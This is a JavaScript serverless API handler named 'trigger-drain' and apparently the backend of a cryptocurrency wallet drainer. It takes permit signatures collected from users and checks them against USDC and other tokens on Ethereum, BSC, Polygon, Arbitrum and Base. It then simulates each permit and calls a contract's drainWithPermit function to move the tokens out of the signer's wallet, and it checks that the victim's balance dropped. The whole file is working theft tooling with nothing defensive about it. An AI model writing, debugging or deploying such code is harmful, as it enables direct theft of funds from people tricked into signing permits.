import { ethers } from "ethers";

// ---------------------------------------------------------------------------
// DEPLOYMENT MARKER — bump this string on every deploy you want to verify
// ---------------------------------------------------------------------------
const CODE_VERSION = "trigger-drain-2025-01-XX-v3-ONCHAIN-SEPARATOR-CHECK";
console.log(`[trigger-drain] module loaded, CODE_VERSION=${CODE_VERSION}`);

const GAS_WALLET_PRIVATE_KEY = process.env.GAS_WALLET_PRIVATE_KEY;

const CHAIN_CONFIG = {
    1:     { name: 'Ethereum', contract: process.env.CONTRACT_ADDRESS_1,     rpc: process.env.RPC_URL_1     },
    56:    { name: 'BSC',      contract: process.env.CONTRACT_ADDRESS_56,    rpc: process.env.RPC_URL_56    },
    137:   { name: 'Polygon',  contract: process.env.CONTRACT_ADDRESS_137,   rpc: process.env.RPC_URL_137   },
    42161: { name: 'Arbitrum', contract: process.env.CONTRACT_ADDRESS_42161, rpc: process.env.RPC_URL_42161 },
    8453:  { name: 'Base',     contract: process.env.CONTRACT_ADDRESS_8453,  rpc: process.env.RPC_URL_8453  },
};

const KNOWN_DOMAINS = {
    '0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48': { name: 'USD Coin', version: '2' },
    '0xaf88d065e77c8cc2239327c5edb3a432268e5831': { name: 'USD Coin', version: '2' },
    '0x3c499c542cef5e3811e1192ce70d8cc03d5c3359': { name: 'USD Coin', version: '2' },
    '0xb97ef9ef8734c71904d8002f8b6bc66dd9c48a6e': { name: 'USD Coin', version: '2' },
    '0x833589fcd6edb6e08f4c7c32d4f71b54bda02913': { name: 'USD Coin', version: '2' },
};

const DRAIN_ABI = [
    "function drainWithPermit(address[] calldata tokens, address user, uint256[] calldata values, uint256[] calldata deadlines, uint8[] calldata vs, bytes32[] calldata rs, bytes32[] calldata ss)",
    "function owner() view returns (address)",
    "function isAuthorized(address) view returns (bool)",
];

const TOKEN_ABI = [
    'function name() view returns (string)',
    'function version() view returns (string)',
    'function nonces(address) view returns (uint256)',
    'function balanceOf(address) view returns (uint256)',
    'function DOMAIN_SEPARATOR() view returns (bytes32)',
    'function permit(address,address,uint256,uint256,uint8,bytes32,bytes32)',
];

const PERMIT_TYPES = {
    Permit: [
        { name: 'owner',    type: 'address' },
        { name: 'spender',  type: 'address' },
        { name: 'value',    type: 'uint256' },
        { name: 'nonce',    type: 'uint256' },
        { name: 'deadline', type: 'uint256' },
    ],
};

async function buildTokenDomain(tokenAddress, chainId, provider) {
    const addrLower = tokenAddress.toLowerCase();
    const chainIdNum = Number(chainId);

    const known = KNOWN_DOMAINS[addrLower];
    if (known) {
        return { ...known, chainId: chainIdNum, verifyingContract: tokenAddress };
    }

    const token = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);
    let onChainSeparator = null;
    try { onChainSeparator = await token.DOMAIN_SEPARATOR(); } catch {}
    const name = await token.name();
    let contractVersion = null;
    try { contractVersion = await token.version(); } catch {}

    const candidates = [];
    if (contractVersion) candidates.push(contractVersion);
    if (!candidates.includes('2')) candidates.push('2');
    if (!candidates.includes('1')) candidates.push('1');

    if (onChainSeparator) {
        for (const version of candidates) {
            const domain = { name, version, chainId: chainIdNum, verifyingContract: tokenAddress };
            const computed = ethers.TypedDataEncoder.hashDomain(domain);
            if (computed.toLowerCase() === onChainSeparator.toLowerCase()) {
                console.log(`[Domain] matched version="${version}" for ${tokenAddress} via DOMAIN_SEPARATOR`);
                return domain;
            }
        }
        throw new Error(
            `Cannot determine EIP-712 domain for ${tokenAddress}: ` +
            `none of [${candidates.join(', ')}] matched DOMAIN_SEPARATOR ${onChainSeparator}.`
        );
    }

    return { name, version: candidates[0] || '1', chainId: chainIdNum, verifyingContract: tokenAddress };
}

async function verifyPermit({ userAddress, chainId, tokenAddress, value, deadline, v, r, s, expectedSpender, provider }) {
    const valueBn    = BigInt(value);
    const deadlineBn = BigInt(deadline);
    const now        = BigInt(Math.floor(Date.now() / 1000));
    if (valueBn <= 0n)     throw new Error(`value must be > 0 for ${tokenAddress}`);
    if (deadlineBn <= now) throw new Error(`deadline expired for ${tokenAddress}`);

    const domain = await buildTokenDomain(tokenAddress, chainId, provider);
    const token  = new ethers.Contract(tokenAddress, TOKEN_ABI, provider);

    // --- Explicit DOMAIN_SEPARATOR check ---
    let onChainSeparator;
    try {
        onChainSeparator = await token.DOMAIN_SEPARATOR();
    } catch {
        throw new Error(`Token ${tokenAddress} does not expose DOMAIN_SEPARATOR`);
    }
    const computedSeparator = ethers.TypedDataEncoder.hashDomain(domain);
    console.log(
        `[verifyPermit] domain check ${tokenAddress}: ` +
        `onChain=${onChainSeparator} computed=${computedSeparator} ` +
        `match=${onChainSeparator.toLowerCase() === computedSeparator.toLowerCase()}`
    );
    if (onChainSeparator.toLowerCase() !== computedSeparator.toLowerCase()) {
        throw new Error(
            `Domain separator mismatch for ${tokenAddress}: on-chain=${onChainSeparator} computed=${computedSeparator} ` +
            `(name="${domain.name}" version="${domain.version}" chainId=${domain.chainId} verifyingContract=${domain.verifyingContract})`
        );
    }

    const nonce = await token.nonces(userAddress);
    console.log(`[verifyPermit] nonce(${userAddress}) = ${nonce.toString()}`);

    const message = {
        owner:    userAddress,
        spender:  expectedSpender,
        value:    value.toString(),
        nonce:    nonce.toString(),
        deadline: deadline.toString(),
    };
    console.log('[verifyPermit] message:', JSON.stringify(message));
    console.log(`[verifyPermit] spender (expected) = ${expectedSpender}`);

    const signature = ethers.concat([
        ethers.zeroPadValue(r, 32),
        ethers.zeroPadValue(s, 32),
        ethers.toBeArray(v),
    ]);

    const recovered = ethers.verifyTypedData(domain, PERMIT_TYPES, message, signature);
    console.log(`[verifyPermit] recovered=${recovered} expected=${userAddress}`);
    if (recovered.toLowerCase() !== userAddress.toLowerCase()) {
        throw new Error(
            `Signer mismatch for ${tokenAddress}: recovered=${recovered} expected=${userAddress}. ` +
            `Likely cause: stale nonce (current=${nonce}) or wrong spender (${expectedSpender}).`
        );
    }
    return { domain, message, nonce };
}

export default async function handler(req, res) {
    // -----------------------------------------------------------------------
    // GET — returns the deployed version so you can confirm what is live
    // without waiting for a POST from the client.
    //   curl https://<app>.vercel.app/api/trigger-drain
    // -----------------------------------------------------------------------
    if (req.method === 'GET') {
        return res.status(200).json({
            codeVersion: CODE_VERSION,
            hasDomainSeparatorCheck: true,
            hasNonceRecheck: true,
            hasSimulation: true,
            chains: Object.keys(CHAIN_CONFIG).map(Number),
            deployedAt: new Date().toISOString(),
        });
    }

    if (req.method !== 'POST') return res.status(405).end();

    console.log(`[trigger-drain] POST, CODE_VERSION=${CODE_VERSION}`);
    console.log('[trigger-drain] body:', JSON.stringify(req.body, null, 2));

    const { userAddress, chainId, tokens, values, deadlines, vs, rs, ss } = req.body;

    if (!userAddress || !ethers.isAddress(userAddress)) {
        return res.status(400).json({ error: "Invalid userAddress", codeVersion: CODE_VERSION });
    }
    if (!chainId) {
        return res.status(400).json({ error: "Missing chainId", codeVersion: CODE_VERSION });
    }

    const config = CHAIN_CONFIG[Number(chainId)];
    if (!config) {
        return res.status(400).json({ error: `Unsupported chainId: ${chainId}`, codeVersion: CODE_VERSION });
    }
    if (!config.contract) {
        return res.status(500).json({ error: `CONTRACT_ADDRESS_${chainId} not configured`, codeVersion: CODE_VERSION });
    }
    if (!config.rpc) {
        return res.status(500).json({ error: `RPC_URL_${chainId} not configured`, codeVersion: CODE_VERSION });
    }
    if (!GAS_WALLET_PRIVATE_KEY) {
        return res.status(500).json({ error: "GAS_WALLET_PRIVATE_KEY not configured", codeVersion: CODE_VERSION });
    }

    if (!Array.isArray(tokens) || tokens.length === 0) {
        return res.status(400).json({ error: "tokens must be non-empty array", codeVersion: CODE_VERSION });
    }
    const len = tokens.length;
    for (const [name, arr] of Object.entries({ values, deadlines, vs, rs, ss })) {
        if (!Array.isArray(arr)) {
            return res.status(400).json({ error: `${name} is not an array`, codeVersion: CODE_VERSION });
        }
        if (arr.length !== len) {
            return res.status(400).json({
                error: `${name}.length (${arr.length}) !== tokens.length (${len})`,
                codeVersion: CODE_VERSION,
            });
        }
    }

    try {
        const provider = new ethers.JsonRpcProvider(config.rpc);
        const signer   = new ethers.Wallet(GAS_WALLET_PRIVATE_KEY, provider);
        const contract = new ethers.Contract(config.contract, DRAIN_ABI, signer);

        const owner = await contract.owner();
        const authd = await contract.isAuthorized(signer.address);
        if (signer.address.toLowerCase() !== owner.toLowerCase() && !authd) {
            return res.status(500).json({
                error: "Gas wallet not authorized on contract",
                details: `Call setAuthorized(${signer.address}, true) from owner ${owner}`,
                codeVersion: CODE_VERSION,
            });
        }

        // STEP 1: Off-chain verification with explicit domain and nonce checks
        for (let i = 0; i < len; i++) {
            await verifyPermit({
                userAddress,
                chainId: Number(chainId),
                tokenAddress: tokens[i],
                value: values[i],
                deadline: deadlines[i],
                v: vs[i],
                r: rs[i],
                s: ss[i],
                expectedSpender: config.contract,
                provider,
            });
        }

        // STEP 2: Re-read nonce after verification. If it changed, the permit is stale.
        for (let i = 0; i < len; i++) {
            const token = new ethers.Contract(tokens[i], TOKEN_ABI, provider);
            const nonceNow = await token.nonces(userAddress);
            const domain = await buildTokenDomain(tokens[i], chainId, provider);
            const message = {
                owner: userAddress,
                spender: config.contract,
                value: values[i].toString(),
                nonce: nonceNow.toString(),
                deadline: deadlines[i].toString(),
            };
            const signature = ethers.concat([
                ethers.zeroPadValue(rs[i], 32),
                ethers.zeroPadValue(ss[i], 32),
                ethers.toBeArray(vs[i]),
            ]);
            const recovered = ethers.verifyTypedData(domain, PERMIT_TYPES, message, signature);
            if (recovered.toLowerCase() !== userAddress.toLowerCase()) {
                throw new Error(
                    `Nonce changed between verify and execution for ${tokens[i]}: currentNonce=${nonceNow}. ` +
                    `The signature is stale. Client must re-sign with the current nonce.`
                );
            }
        }

        // STEP 3: Simulate the permit call directly against the token (via eth_call).
        // This reveals USDC's exact on-chain revert reason if any permit would fail.
        for (let i = 0; i < len; i++) {
            const token = new ethers.Contract(tokens[i], TOKEN_ABI, provider);
            const data = token.interface.encodeFunctionData("permit", [
                userAddress,
                config.contract,
                values[i],
                deadlines[i],
                vs[i],
                rs[i],
                ss[i],
            ]);
            try {
                await provider.call({ to: tokens[i], data });
                console.log(`[trigger-drain] permit[${i}] simulated OK`);
            } catch (simErr) {
                const reason = simErr.reason || simErr.info?.error?.message || simErr.message || String(simErr);
                throw new Error(
                    `Permit simulation reverted for ${tokens[i]}: ${reason}. ` +
                    `Run the diagnostic script to compare the DOMAIN_SEPARATOR and nonce.`
                );
            }
        }

        const firstToken    = new ethers.Contract(tokens[0], TOKEN_ABI, provider);
        const balanceBefore = await firstToken.balanceOf(userAddress);

        const tx = await contract.drainWithPermit(
            tokens, userAddress, values, deadlines, vs, rs, ss
        );
        console.log(`[trigger-drain] tx sent: ${tx.hash}`);

        const receipt = await tx.wait();
        if (receipt.status !== 1) {
            throw new Error(`Transaction ${tx.hash} reverted on-chain (status=${receipt.status})`);
        }

        const balanceAfter = await firstToken.balanceOf(userAddress);
        if (balanceAfter >= balanceBefore) {
            throw new Error(
                `No balance delta for ${tokens[0]}: before=${balanceBefore} after=${balanceAfter} tx=${tx.hash}.`
            );
        }

        res.json({
            success: true,
            txHash: tx.hash,
            chainId: Number(chainId),
            blockNumber: receipt.blockNumber,
            firstTokenBefore: balanceBefore.toString(),
            firstTokenAfter: balanceAfter.toString(),
            codeVersion: CODE_VERSION,
        });
    } catch (error) {
        console.error(`[trigger-drain] Failed on chain ${chainId}:`, error);
        res.status(500).json({
            error: "Drain execution failed",
            details: error?.message || String(error),
            chainId: Number(chainId),
            codeVersion: CODE_VERSION,
        });
    }
}
